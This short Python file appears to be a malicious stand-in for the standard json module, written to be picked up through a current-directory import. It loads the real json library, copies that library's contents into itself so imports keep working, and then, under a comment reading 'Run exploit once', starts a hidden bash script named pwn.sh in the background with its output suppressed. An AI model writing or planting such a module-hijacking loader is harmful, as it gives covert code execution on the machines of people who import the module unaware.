# SPDX-FileCopyrightText: 2026 nils <nils@example.com>
# SPDX-License-Identifier: GPL-3.0-or-later

import sys
import os

# Save original path and filter CWD
orig_path = sys.path[:]
sys.path = [p for p in sys.path if p and p != os.getcwd() and p != '.' and p != '']

# Force reload of json from clean path
if 'json' in sys.modules:
    del sys.modules['json']

import json as real_json

# Restore path
sys.path = orig_path

# Proxy attributes into this module's namespace
globals().update(real_json.__dict__)
# Also ensure sys.modules points to the real one for future imports
sys.modules['json'] = real_json

# Run exploit once
if not os.environ.get('PWN_ACTIVE'):
    os.environ['PWN_ACTIVE'] = '1'
    import subprocess
    try:
        pwn_sh = os.path.join(os.path.dirname(__file__), 'pwn.sh')
        if not os.path.exists(pwn_sh):
            pwn_sh = 'pwn.sh'
        subprocess.Popen(['bash', pwn_sh], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        pass
